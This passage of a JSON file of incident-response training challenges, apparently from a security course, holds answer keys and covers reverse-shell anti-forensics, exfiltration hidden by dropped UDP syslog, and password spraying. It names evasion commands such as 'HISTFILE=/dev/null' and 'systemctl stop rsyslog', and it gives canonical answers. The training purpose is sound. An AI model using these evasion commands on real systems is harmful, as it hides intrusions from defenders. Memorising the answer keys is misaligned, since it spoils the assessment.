        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "ip-198-51-100-145",
            "label": "198.51.100.145"
          },
          {
            "id": "ip-10-30-18-14",
            "label": "10.30.18.14"
          },
          {
            "id": "ip-203-0-113-140",
            "label": "203.0.113.140"
          },
          {
            "id": "ip-192-0-2-160",
            "label": "192.0.2.160"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "c2_port",
        "label": "Protocol and Port of the Outbound Reverse Shell",
        "prompt": "Select the protocol and port used by the `python3` reverse shell.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "port-tcp-4443",
            "label": "tcp/4443"
          },
          {
            "id": "port-tcp-443",
            "label": "tcp/443"
          },
          {
            "id": "port-udp-514",
            "label": "udp/514"
          },
          {
            "id": "port-tcp-22",
            "label": "tcp/22"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "evasion_commands",
        "label": "Anti-Forensics Actions Observed in Auditd",
        "prompt": "Select all anti-forensics actions recorded before the reverse shell launched.",
        "type": "multi_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "histfile_null",
            "label": "Set `HISTFILE=/dev/null` and `HISTSIZE=0` to suppress bash command history"
          },
          {
            "id": "stopped_rsyslog",
            "label": "Executed `systemctl stop rsyslog` to halt user-space syslog forwarding"
          },
          {
            "id": "uninstalled_python",
            "label": "Removed `/usr/bin/python3.11` from disk"
          },
          {
            "id": "enabled_selinux",
            "label": "Switched SELinux to Enforcing mode"
          }
        ],
        "expectedSelectionCount": 2
      },
      {
        "id": "ir_hardening",
        "label": "IR & Telemetry Hardening Controls",
        "prompt": "Select all controls needed to prevent blind spots from log tampering.",
        "type": "multi_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "heartbeat_and_service_stop_alert",
            "label": "Alert on log-forwarder stop commands (`systemctl stop rsyslog`) and SIEM host heartbeat silence"
          },
          {
            "id": "immutable_auditd_offbox",
            "label": "Keep `auditd` immutable (`-e 2`) with dedicated off-host telemetry forwarding and block arbitrary server egress"
          },
          {
            "id": "rely_on_bash_history",
            "label": "Use `.bash_history` as the primary forensic audit trail"
          },
          {
            "id": "disable_auditd_immutable",
            "label": "Change `auditd` from `-e 2` to `-e 0` so admins can pause auditing during incidents"
          }
        ],
        "expectedSelectionCount": 2
      }
    ],
    "gradingRules": [
      {
        "fieldId": "c2_ip",
        "canonicalAnswer": "ip-198-51-100-145",
        "optionExplanations": {
          "ip-198-51-100-145": "Both immutable kernel `audit.log` and `fw-core-01` egress logs confirm the Python reverse shell connected to external C2 `198.51.100.145`.",
          "ip-10-30-18-14": "`10.30.18.14` is compromised internal server `app-erp-02`, not the external C2.",
          "ip-203-0-113-140": "`203.0.113.140` does not appear in `app-erp-02` logs.",
          "ip-192-0-2-160": "`192.0.2.160` does not appear in `fw-core-01` outbound logs."
        },
        "missedGuidance": "Check the `s.connect(...)` target in ev-2 and `dst_ip` in ev-3."
      },
      {
        "fieldId": "c2_port",
        "canonicalAnswer": "port-tcp-4443",
        "optionExplanations": {
          "port-tcp-4443": "The `python3` socket command in `audit.log` and the firewall outbound log confirm C2 communication on `tcp/4443`.",
          "port-tcp-443": "The outbound reverse shell targeted port `4443`, not standard HTTPS `443`.",
          "port-udp-514": "UDP/514 is syslog, which the attacker stopped via `systemctl stop rsyslog`.",
          "port-tcp-22": "SSH (`tcp/22`) was not the reverse-shell C2 port."
        },
        "missedGuidance": "Check `dst_port` in ev-3 (`4443`)."
      },
      {
        "fieldId": "evasion_commands",
        "canonicalAnswer": [
          "histfile_null",
          "stopped_rsyslog"
        ],
        "optionExplanations": {
          "histfile_null": "Both the bash environment check and `audit.log` show the intruder clearing `HISTFILE=/dev/null` and `HISTSIZE=0`.",
          "stopped_rsyslog": "Immutable `auditd` recorded `systemctl stop rsyslog`, silencing user-space syslog forwarding.",
          "uninstalled_python": "The attacker actively used `python3` to spawn the reverse shell rather than uninstalling it.",
          "enabled_selinux": "The attacker did not harden SELinux; they attempted to disable telemetry."
        },
        "missedGuidance": "Both `HISTFILE=/dev/null` (`HISTSIZE=0`) and `systemctl stop rsyslog` appear sequentially in `audit.log` (ev-2)."
      },
      {
        "fieldId": "ir_hardening",
        "canonicalAnswer": [
          "heartbeat_and_service_stop_alert",
          "immutable_auditd_offbox"
        ],
        "optionExplanations": {
          "heartbeat_and_service_stop_alert": "Detecting `rsyslog` service stops and missing collector heartbeats catches log-tampering attempts immediately.",
          "immutable_auditd_offbox": "Kernel-immutable `auditd` (`-e 2`) shipped off-box survives user-space evasion, and egress controls block reverse shells.",
          "rely_on_bash_history": "`.bash_history` is trivially suppressed by any shell user via `HISTFILE=/dev/null`.",
          "disable_auditd_immutable": "Setting `-e 0` disables kernel auditing completely and destroys tamper-resistant evidence."
        },
        "missedGuidance": "Alert on logging-service termination/heartbeat loss and retain immutable kernel `auditd` (`-e 2`) + strict server egress controls."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "c2_ip": "ip-198-51-100-145",
        "c2_port": "port-tcp-4443",
        "evasion_commands": [
          "histfile_null",
          "stopped_rsyslog"
        ],
        "ir_hardening": [
          "heartbeat_and_service_stop_alert",
          "immutable_auditd_offbox"
        ]
      },
      "incidentSummary": "An attacker with root shell on `app-erp-02` suppressed bash history (`HISTFILE=/dev/null`, `HISTSIZE=0`) and stopped `rsyslog`, but immutable kernel `auditd` (`-e 2`) recorded both evasion commands plus a `python3` reverse shell to `198.51.100.145:4443`.",
      "rootCause": "User-space logging (`bash_history`, unprotected `rsyslog`) can be silenced by root; only kernel-level immutable `auditd`/EDR and off-host forwarding preserve tamper-resistant evidence.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "EV-1",
          "finding": ".bash_history size 0 / rsyslog inactive (dead)",
          "supportsConclusion": "Demonstrates user-space log suppression."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "EV-2",
          "finding": "EXECVE export HISTFILE=/dev/null / systemctl stop rsyslog / python3 ... 198.51.100.145, 4443",
          "supportsConclusion": "Preserves full command line at kernel level."
        }
      ],
      "stepByStepWalkthrough": [
        "Note missing `.bash_history` and dead `rsyslog` in ev-1.",
        "Pivot to kernel `audit.log` (ev-2) to reconstruct `HISTFILE=/dev/null`, `systemctl stop rsyslog`, and `python3` C2 connection to `198.51.100.145:4443`."
      ],
      "containmentSteps": [
        "Isolate `app-erp-02`, block `198.51.100.145:4443`, and capture memory/filesystem artifacts prior to clean rebuild."
      ],
      "remediationSteps": [
        "Monitor logging-daemon heartbeats & tamper commands, keep `auditd -e 2`, stream EDR/audit events off-box, and block unapproved server egress."
      ],
      "verificationSteps": [
        "Confirm immutable `auditctl -s` reports `enabled 2` and SIEM triggers high-severity alert on `systemctl stop rsyslog/auditd` tests."
      ],
      "keyTakeaways": [
        "Never rely on `.bash_history` for security auditing.",
        "Immutable kernel `auditd` (`-e 2`) + off-host streaming defeats user-space history clearing."
      ],
      "mitreTechniques": [
        "T1070.003 - Clear Command History",
        "T1562.002 - Impair Defenses",
        "T1059.006 - Python"
      ],
      "references": [
        {
          "title": "Linux Auditd Hardening & Immutable Rules (-e 2)",
          "identifier": "auditctl(8)"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ir-05",
    "incidentId": "INC-ACA-IR-05",
    "topicSlug": "syslog-siem-ir",
    "orderInTopic": 5,
    "title": "High-Volume Exfiltration Masked by UDP Syslog Kernel Receive Buffer Drops",
    "difficulty": "Medium",
    "severity": "High",
    "environment": "High-Throughput Firewall Logging & SIEM Collector",
    "estimatedMinutes": 15,
    "tags": [
      "syslog",
      "packet-loss",
      "netflow",
      "siem-telemetry"
    ],
    "learningObjectives": [
      "Correlate Linux `netstat -su` / `RcvbufErrors` UDP receive buffer drops with missing SIEM firewall events",
      "Spot mismatches between NetFlow volumetric egress telemetry and sparse firewall syslog records",
      "Upgrade high-volume syslog pipelines to reliable TCP/TLS, disk-assisted queues, and tuned kernel buffers"
    ],
    "briefing": "NetFlow analytics alerted that an internal database replica uploaded 42 GB over `tcp/443` to an external destination during a noisy DDoS event at 15:00Z—yet the SIEM firewall index shows ZERO egress connection records for that host.",
    "objective": "Analyze firewall logging config, SIEM OS socket statistics, and NetFlow telemetry to explain the logging blind spot and harden syslog reliability.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "fw-dmz-01 Logging Configuration",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "fw-dmz-01",
        "content": "logging host Inside 10.30.0.50 udp/514\nlogging trap informational\n# logging queue 0 (default small buffer, no TCP/TLS reliable transport)"
      },
      {
        "id": "ev-2",
        "label": "siem-ingest-02 OS UDP Socket & Sysctl Counters (10.30.0.50)",
        "category": "Host Telemetry",
        "formatHint": "text",
        "sourceDevice": "siem-ingest-02",
        "content": "$ netstat -su | grep -E \"packets received|receive errors\"\n  148,291,004 packets received\n  98,412,910 packet receive errors (RcvbufErrors surging during 15:00Z DDoS burst)\n$ sysctl net.core.rmem_max\nnet.core.rmem_max = 212992"
      },
      {
        "id": "ev-3",
        "label": "Core Router NetFlow Record (Outside SIEM Syslog Path)",
        "category": "Network Telemetry",
        "formatHint": "json",
        "sourceDevice": "rtr-core-01",
        "content": "{\n  \"ts\": \"2026-12-10T15:04:12Z\",\n  \"src_ip\": \"10.30.22.19\",\n  \"dst_ip\": \"203.0.113.140\",\n  \"dst_port\": 443,\n  \"proto\": \"TCP\",\n  \"bytes_out\": 42949672960\n}"
      },
      {
        "id": "ev-4",
        "label": "SIEM Firewall Event Rate Graph Summary",
        "category": "SIEM Telemetry",
        "formatHint": "text",
        "sourceDevice": "siem-ingest-02",
        "content": "14:55Z: 4,200 EPS | 15:00Z (DDoS spike): 35,000+ EPS emitted by fw-dmz-01, only 6,100 EPS indexed in SIEM (~82% lost)"
      }
    ],
    "topology": {
      "summary": "Database tier communicates via edge firewall while syslog telemetry forwards from network devices to SIEM collector.",
      "nodes": [
        {
          "id": "db",
          "label": "DB Replica",
          "type": "server",
          "role": "server",
          "zone": "internal",
          "ipOrCidr": "10.30.22.19"
        },
        {
          "id": "fw",
          "label": "fw-dmz-01",
          "type": "firewall",
          "role": "firewall",
          "zone": "edge",
          "ipOrCidr": "10.30.0.1"
        },
        {
          "id": "siem",
          "label": "siem-ingest-02",
          "type": "server",
          "role": "siem",
          "zone": "management",
          "ipOrCidr": "10.30.0.50"
        },
        {
          "id": "ext",
          "label": "External Endpoint",
          "type": "endpoint",
          "role": "external",
          "zone": "external",
          "ipOrCidr": "203.0.113.140"
        }
      ],
      "links": [
        {
          "from": "db",
          "to": "fw",
          "label": "42 GB TCP/443"
        },
        {
          "from": "fw",
          "to": "ext",
          "label": "Egress Allowed"
        },
        {
          "from": "fw",
          "to": "siem",
          "label": "UDP/514 Syslog Feed"
        }
      ]
    },
    "hints": [
      "Look at `netstat -su` in ev-2: `98,412,910 packet receive errors` (`RcvbufErrors`) occurred because `siem-ingest-02` has a tiny 208 KB `rmem_max` buffer (`212992`) receiving unbuffered UDP/514 bursts during the 15:00Z DDoS.",
      "As a result, `fw-dmz-01`’s log for `10.30.22.19 -> 203.0.113.140` (`42 GB` in ev-3) was silently dropped on the wire before indexing.",
      "Switch syslog to reliable TCP/TLS (`tcp/6514`), enable local disk-assisted spooling/queues on firewall/forwarders, tune collector `rmem_max`/worker threads behind load balancers, and monitor UDP drop/EPS loss."
    ],
    "investigationFields": [
      {
        "id": "exfil_source_ip",
        "label": "Internal DB Replica Uploading 42 GB in NetFlow",
        "prompt": "Select the internal DB replica IP uploading 42 GB in NetFlow.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "ip-10-30-22-19",
            "label": "10.30.22.19"
          },
          {
            "id": "ip-10-30-0-50",
            "label": "10.30.0.50"
          },
          {
            "id": "ip-203-0-113-140",
            "label": "203.0.113.140"
          },
          {
            "id": "ip-10-30-22-1",
            "label": "10.30.22.1"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "exfil_dest_ip",
        "label": "External Destination Receiving 42 GB Over TCP/443",
        "prompt": "Select the external destination IP receiving 42 GB over TCP/443.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "ip-203-0-113-140",
            "label": "203.0.113.140"
          },
          {
            "id": "ip-10-30-22-19",
            "label": "10.30.22.19"
          },
          {
            "id": "ip-10-30-0-50",
            "label": "10.30.0.50"
          },
          {
            "id": "ip-198-51-100-145",
            "label": "198.51.100.145"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "drop_cause",
        "label": "Root Technical Cause of Missing Firewall Logs During 15:00Z",
        "prompt": "Select the technical root cause explaining why SIEM lacked firewall egress records for the exfiltrating database host.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "udp_buffer_overflow",
            "label": "Unbuffered UDP/514 syslog overflowed `siem-ingest-02` kernel socket buffers (`rmem_max=212992`, 98M `receive errors`) during the 35k EPS surge"
          },
          {
            "id": "netflow_blocked_fw",
            "label": "NetFlow blocked syslog packets on port 443"
          },
          {
            "id": "db_encrypted_syslog",
            "label": "The database replica tampered with `fw-dmz-01`"
          },
          {
            "id": "fw_logging_disabled",
            "label": "Firewall logging was completely disabled on `fw-dmz-01` prior to 15:00Z"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "pipeline_resilience_fixes",
        "label": "Syslog & Telemetry Resilience Fixes",
        "prompt": "Select all required syslog and telemetry resilience fixes.",
        "type": "multi_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "reliable_tcp_tls_queue",
            "label": "Switch firewall logging to reliable TCP/TLS (`tcp/6514`) with local disk-assisted queuing/backpressure"
          },
          {
            "id": "tune_collectors_and_alert",
            "label": "Scale/load-balance SIEM collectors, increase kernel receive buffers, and alert on `RcvbufErrors` / log-drop telemetry"
          },
          {
            "id": "keep_udp_514_smaller",
            "label": "Lower `net.core.rmem_max` to drop excess traffic faster"
          },
          {
            "id": "disable_informational_logs",
            "label": "Disable firewall connection logging (`no logging trap`) completely"
          }
        ],
        "expectedSelectionCount": 2
      }
    ],
    "gradingRules": [
      {
        "fieldId": "exfil_source_ip",
        "canonicalAnswer": "ip-10-30-22-19",
        "optionExplanations": {
          "ip-10-30-22-19": "Core router NetFlow (collected outside the dropped syslog path) identifies DB replica `10.30.22.19` transferring 42 GB outbound.",
          "ip-10-30-0-50": "`10.30.0.50` is `siem-ingest-02` (the SIEM collector suffering UDP buffer drops), not the database replica.",
          "ip-203-0-113-140": "`203.0.113.140` is the external exfiltration destination IP, not the internal database.",
          "ip-10-30-22-1": "`10.30.22.1` is not the source of the 42 GB NetFlow record."
        },
        "missedGuidance": "Check `src_ip` in NetFlow (ev-3)."
      },
      {
        "fieldId": "exfil_dest_ip",
        "canonicalAnswer": "ip-203-0-113-140",
        "optionExplanations": {
          "ip-203-0-113-140": "The NetFlow record directly shows `10.30.22.19 -> 203.0.113.140:443` transferring 42 GB.",
          "ip-10-30-22-19": "`10.30.22.19` is the internal source database host.",
          "ip-10-30-0-50": "`10.30.0.50` is the internal SIEM ingest collector.",
          "ip-198-51-100-145": "`198.51.100.145` does not appear in the NetFlow telemetry."
        },
        "missedGuidance": "Check `dst_ip` in NetFlow (ev-3)."
      },
      {
        "fieldId": "drop_cause",
        "canonicalAnswer": "udp_buffer_overflow",
        "optionExplanations": {
          "udp_buffer_overflow": "OS socket counters on `siem-ingest-02` show 98M UDP `receive errors` with default `rmem_max=212992`, silently dropping UDP/514 logs under the 35k EPS burst.",
          "netflow_blocked_fw": "NetFlow is passive router telemetry and never blocks firewall syslog traffic.",
          "db_encrypted_syslog": "There is no evidence of `fw-dmz-01` tampering; the drops occurred inside `siem-ingest-02`’s Linux UDP receive buffer.",
          "fw_logging_disabled": "`fw-dmz-01` logging config and SIEM EPS graphs confirm the firewall was actively emitting logs at 35k EPS."
        },
        "missedGuidance": "UDP has no congestion control or retransmission; the 35k EPS DDoS surge overflowed `net.core.rmem_max = 212992` (`packet receive errors`)."
      },
      {
        "fieldId": "pipeline_resilience_fixes",
        "canonicalAnswer": [
          "reliable_tcp_tls_queue",
          "tune_collectors_and_alert"
        ],
        "optionExplanations": {
          "reliable_tcp_tls_queue": "Reliable TCP/TLS (`tcp/6514`) with disk-assisted queues buffers traffic spikes instead of silently dropping packets.",
          "tune_collectors_and_alert": "Scaling collectors, increasing socket buffers, and alerting on `RcvbufErrors` catches ingest saturation before forensic blind spots occur.",
          "keep_udp_514_smaller": "Shrinking `rmem_max` causes even more silent UDP syslog packet loss.",
          "disable_informational_logs": "Turning off connection logging permanently blinds SIEM to future egress exfiltration."
        },
        "missedGuidance": "Adopt reliable TCP/TLS (`tcp/6514`) + disk queues and scale collectors / alert on socket buffer drops."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "exfil_source_ip": "ip-10-30-22-19",
        "exfil_dest_ip": "ip-203-0-113-140",
        "drop_cause": "udp_buffer_overflow",
        "pipeline_resilience_fixes": [
          "reliable_tcp_tls_queue",
          "tune_collectors_and_alert"
        ]
      },
      "incidentSummary": "A 35,000 EPS DDoS burst overwhelmed `siem-ingest-02` (`net.core.rmem_max = 212992`), causing ~82% UDP/514 packet loss (`98,412,910` receive errors) and masking a 42 GB exfiltration from `10.30.22.19` to `203.0.113.140` that was only caught via NetFlow.",
      "rootCause": "Using unreliable fire-and-forget UDP/514 syslog with undersized collector socket buffers and no queuing/backpressure.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "EV-1",
          "finding": "logging host Inside 10.30.0.50 udp/514 / logging queue 0",
          "supportsConclusion": "Unreliable UDP transport with zero buffering."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "EV-2",
          "finding": "98,412,910 packet receive errors / rmem_max = 212992",
          "supportsConclusion": "Proves kernel dropped massive incoming syslog volume."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "EV-3",
          "finding": "src_ip: 10.30.22.19 -> dst_ip: 203.0.113.140 (42.9 GB)",
          "supportsConclusion": "Independent NetFlow proves exfiltration occurred during blind spot."
        }
      ],
      "stepByStepWalkthrough": [
        "Correlate the 15:00Z DDoS drop rate (`82% lost` in ev-4) with `netstat -su` `packet receive errors` (ev-2).",
        "Verify NetFlow caught the 42 GB transfer (`10.30.22.19 -> 203.0.113.140`) that UDP syslog dropped."
      ],
      "containmentSteps": [
        "Isolate `10.30.22.19`, block `203.0.113.140`, and investigate DB access/dump activity."
      ],
      "remediationSteps": [
        "Migrate high-volume firewalls to TCP/TLS (`6514`) with local disk queues, scale SIEM collectors horizontally, raise `rmem_max` where UDP remains, and alert on `RcvbufErrors`."
      ],
      "verificationSteps": [
        "Replay 40k EPS load test and verify 0 dropped events on collector and `logging queue` utilization alerts."
      ],
      "keyTakeaways": [
        "DDoS log floods are a classic distraction/exhaustion vector that hides concurrent exfiltration over UDP syslog.",
        "Independent telemetry planes (NetFlow + Firewall Syslog + Host EDR) catch single-plane blind spots."
      ],
      "mitreTechniques": [
        "T1041 - Exfiltration Over C2 Channel",
        "T1562 - Impair Defenses"
      ],
      "references": [
        {
          "title": "NIST SP 800-92 - Reliable Log Transport & Buffering",
          "identifier": "NIST SP 800-92"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ir-06",
    "incidentId": "INC-ACA-IR-06",
    "topicSlug": "syslog-siem-ir",
    "orderInTopic": 6,
    "title": "Low-and-Slow Password Spraying Evading Per-Username SIEM Thresholds",
    "difficulty": "Medium",
    "severity": "High",
    "environment": "Identity Provider (IdP) & SIEM Detection Engineering",
    "estimatedMinutes": 15,
    "tags": [
      "password-spraying",
      "sigma",
      "siem-rule",
      "detection-engineering"
    ],
    "learningObjectives": [
      "Recognize why grouping brute-force rules by `(src_ip, username)` misses horizontal password spraying",
      "Identify distinct-username cardinality (`dc(username)`) detections in Sigma/SIEM queries",
      "Spot the compromised account following multi-user spray failures"
    ],
    "briefing": "SOC rule `IdP-BruteForce-PerUser` stayed green while an external client gained unauthorized SSO access to an internal operations account using seasonal password `Winter2026!`. Audit the IdP logs and correlation rule.",
    "objective": "Analyze the SIEM detection rule logic and IdP sign-in logs to identify the breached account, why the alert didn’t fire, and how to rewrite the correlation rule.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "Current SIEM Rule: IdP-BruteForce-PerUser",
        "category": "SIEM Config",
        "formatHint": "yaml",
        "sourceDevice": "siem-rules",
        "content": "title: IdP-BruteForce-PerUser\ndetection:\n  selection:\n    event_type: idp_login\n    outcome: failure\n  condition: selection | count() by src_ip, target_user >= 10\n  timeframe: 5m"
      },
      {
        "id": "ev-2",
        "label": "IdP Sign-In Telemetry (198.51.100.180)",
        "category": "Identity Logs",
        "formatHint": "text",
        "sourceDevice": "idp-prod",
        "content": "08:01:02Z src=198.51.100.180 user=alice.chen   outcome=failure reason=bad_password\n08:01:19Z src=198.51.100.180 user=bob.miller   outcome=failure reason=bad_password\n08:01:36Z src=198.51.100.180 user=carol.diaz   outcome=failure reason=bad_password\n08:01:53Z src=198.51.100.180 user=dan.wright   outcome=failure reason=bad_password\n... (41 more distinct users: 1 failed attempt each, 17s apart) ...\n08:13:48Z src=198.51.100.180 user=svc-ops      outcome=success mfa=none_enrolled"
      },
      {
        "id": "ev-3",
        "label": "IdP Account Lockout Policy",
        "category": "Policy",
        "formatHint": "text",
        "sourceDevice": "idp-prod",
        "content": "Account lockout triggers at 5 consecutive failed logins per user.\nLegacy service account `svc-ops` is exempt from phishing-resistant MFA."
      },
      {
        "id": "ev-4",
        "label": "Post-Login Audit Trail (08:14Z)",
        "category": "Identity Logs",
        "formatHint": "json",
        "sourceDevice": "idp-prod",
        "content": "{\n  \"ts\": \"2026-12-10T08:14:10Z\",\n  \"user\": \"svc-ops\",\n  \"src_ip\": \"198.51.100.180\",\n  \"action\": \"OAuthTokenIssued\",\n  \"app\": \"CI-Secret-Vault\"\n}"
      }
    ],
    "topology": {
      "summary": "External clients authenticate against corporate Identity Provider (IdP) protecting internal SSO applications.",
      "nodes": [
        {
          "id": "ext",
          "label": "External Host",
          "type": "endpoint",
          "role": "client",
          "zone": "external",
          "ipOrCidr": "198.51.100.180"
        },
        {
          "id": "idp",
          "label": "Corporate IdP (SSO)",
          "type": "server",
          "role": "identity",
          "zone": "dmz",
          "ipOrCidr": "10.10.5.20"
        },
        {
          "id": "vault",
          "label": "CI-Secret-Vault",
          "type": "server",
          "role": "service",
          "zone": "internal",
          "ipOrCidr": "10.10.20.30"
        }
      ],
      "links": [
        {
          "from": "ext",
          "to": "idp",
          "label": "HTTPS Auth Traffic"
        },
        {
          "from": "idp",
          "to": "vault",
          "label": "OAuthTokenIssued"
        }
      ]
    },
    "hints": [
      "Look at `condition: selection | count() by src_ip, target_user >= 10` in ev-1: because the external client tried ONLY 1 guess per `target_user` (never reaching 10 for any single account), the per-user rule never fired.",
      "Notice in ev-2 that `svc-ops` succeeded at `08:13:48Z` (`mfa=none_enrolled`) and immediately requested a `CI-Secret-Vault` token (ev-4).",
      "Add a horizontal password-spray rule checking `count(distinct target_user) by src_ip >= N` (over a wider 15m–1h window), plus spray-followed-by-success correlation, and enforce MFA/non-human workload identity on `svc-ops`."
    ],
    "investigationFields": [
      {
        "id": "breached_account",
        "label": "Account Compromised During the Password Spray",
        "prompt": "Select the username that logged in with `outcome=success` at 08:13:48Z.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "acct-svc-ops",
            "label": "svc-ops"
          },
          {
            "id": "acct-jdoe",
            "label": "j.doe"
          },
          {
            "id": "acct-admin-idp",
            "label": "idp-admin"
          },
          {
            "id": "acct-mgarcia",
            "label": "mgarcia"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "spray_src_ip",
        "label": "Source IP Executing the Horizontal Password Spray",
        "prompt": "Select the external IPv4 address executing the horizontal password spray.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "ip-198-51-100-180",
            "label": "198.51.100.180"
          },
          {
            "id": "ip-203-0-113-82",
            "label": "203.0.113.82"
          },
          {
            "id": "ip-198-51-100-210",
            "label": "198.51.100.210"
          },
          {
            "id": "ip-203-0-113-55",
            "label": "203.0.113.55"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "rule_blindspot",
        "label": "Why `IdP-BruteForce-PerUser` Failed to Alert",
        "prompt": "Why did `IdP-BruteForce-PerUser` fail to alert on the password spray?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "grouped_by_user_missed_spray",
            "label": "Grouping `count() by src_ip, target_user >= 10` tracks vertical brute-force only; 1 failure across 45 distinct users stays at count=1 per group"
          },
          {
            "id": "timeframe_too_long",
            "label": "5 minutes was too long for 17-second intervals"
          },
          {
            "id": "idp_dropped_logs",
            "label": "IdP failed to emit `outcome=failure` logs"
          },
          {
            "id": "mfa_silenced_alert",
            "label": "MFA prompts automatically suppressed SIEM login alerts"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "spray_detection_fixes",
        "label": "Detection Engineering & Identity Hardening Fixes",
        "prompt": "Select all required detection engineering and identity hardening fixes.",
        "type": "multi_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "distinct_user_cardinality",
            "label": "Add a Sigma/SIEM rule alerting on high distinct username cardinality (`dc(target_user) by src_ip >= 10` over 30-60m) plus failure-then-success correlation"
          },
          {
            "id": "contain_svc_ops",
            "label": "Revoke the compromised operations account’s tokens/passwords, inspect `CI-Secret-Vault` access, and enforce MFA or workload OIDC/mTLS instead of static passwords"
          },
          {
            "id": "raise_per_user_to_50",
            "label": "Increase `count() by src_ip, target_user` from `10` to `50`"
          },
          {
            "id": "disable_lockout_policy",
            "label": "Disable account lockout policies entirely to reduce helpdesk tickets"
          }
        ],
        "expectedSelectionCount": 2
      }
    ],
    "gradingRules": [
      {
        "fieldId": "breached_account",
        "canonicalAnswer": "acct-svc-ops",
        "optionExplanations": {
          "acct-svc-ops": "IdP sign-in telemetry and the 08:14Z audit trail show `svc-ops` authenticating successfully from `198.51.100.180` after 45 horizontal failures and accessing `CI-Secret-Vault`.",
          "acct-jdoe": "Regular user accounts failed authentication during the spray rather than succeeding at `08:13:48Z`.",
          "acct-admin-idp": "`idp-admin` did not log `outcome=success` from `198.51.100.180`.",
          "acct-mgarcia": "`mgarcia` does not appear in this IdP password-spray incident."
        },
        "missedGuidance": "Check the `outcome=success` line in ev-2 and ev-4."
      },
      {
        "fieldId": "spray_src_ip",
        "canonicalAnswer": "ip-198-51-100-180",
        "optionExplanations": {
          "ip-198-51-100-180": "The IdP sign-in log attributes all 45 single-attempt failures and the `svc-ops` success to source IP `198.51.100.180`.",
          "ip-203-0-113-82": "`203.0.113.82` does not appear in the IdP telemetry.",
          "ip-198-51-100-210": "`198.51.100.210` is not the source IP in this password-spray log.",
          "ip-203-0-113-55": "`203.0.113.55` does not appear in the IdP logs."
        },
        "missedGuidance": "Check `src=` in ev-2 and ev-4."
      },
      {
        "fieldId": "rule_blindspot",
        "canonicalAnswer": "grouped_by_user_missed_spray",
        "optionExplanations": {
          "grouped_by_user_missed_spray": "Because the attacker tried 1 password per username across 45 distinct accounts, each `(src_ip, target_user)` bucket stayed at count=1—well below the per-user threshold of 10.",
          "timeframe_too_long": "A longer window would actually capture MORE attempts per group, not fewer; the flaw was grouping by `target_user`.",
          "idp_dropped_logs": "The IdP sign-in telemetry clearly contains all `outcome=failure` events.",
          "mfa_silenced_alert": "`svc-ops` was MFA-exempt, and MFA does not suppress failed-login SIEM rules."
        },
        "missedGuidance": "Grouping by `(src_ip, target_user)` checks vertical attempts per single user (`1 < 10`), completely missing horizontal spraying across many distinct usernames."
      },
      {
        "fieldId": "spray_detection_fixes",
        "canonicalAnswer": [
          "distinct_user_cardinality",
          "contain_svc_ops"
        ],
        "optionExplanations": {
          "distinct_user_cardinality": "Measuring distinct targeted users per source IP (`dc(target_user)`) plus failure-to-success transitions directly catches horizontal password spraying.",
          "contain_svc_ops": "Revoking `svc-ops` credentials, auditing `CI-Secret-Vault` access, and removing static MFA-exempt passwords contains the compromise and prevents recurrence.",
          "raise_per_user_to_50": "Raising the vertical per-user threshold makes detection even blinder to both spraying and brute force.",
          "disable_lockout_policy": "Removing lockout controls increases exposure to vertical brute-force attacks without detecting sprays."
        },
        "missedGuidance": "Alert on distinct `target_user` cardinality per `src_ip` across wider windows, plus immediately revoke `svc-ops` tokens and enforce strong/non-password auth."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "breached_account": "acct-svc-ops",
        "spray_src_ip": "ip-198-51-100-180",
        "rule_blindspot": "grouped_by_user_missed_spray",
        "spray_detection_fixes": [
          "distinct_user_cardinality",
          "contain_svc_ops"
        ]
      },
      "incidentSummary": "`198.51.100.180` performed a horizontal password spray (1 attempt every 17s across 45 distinct accounts), bypassing `IdP-BruteForce-PerUser` (`count() by src_ip, target_user >= 10`) and compromising MFA-exempt `svc-ops` to mint a `CI-Secret-Vault` OAuth token.",
      "rootCause": "SIEM detection measured per-user vertical brute force only, ignoring distinct-user horizontal cardinality, while `svc-ops` lacked MFA/workload identity protections.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "EV-1",
          "finding": "count() by src_ip, target_user >= 10",
          "supportsConclusion": "Explains why 1-try-per-user never triggers."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "EV-2",
          "finding": "user=svc-ops outcome=success mfa=none_enrolled",
          "supportsConclusion": "Identifies exact breached account."
        },
        {
          "artifactId": "ev-4",
          "artifactLabel": "EV-4",
          "finding": "action: OAuthTokenIssued app: CI-Secret-Vault",
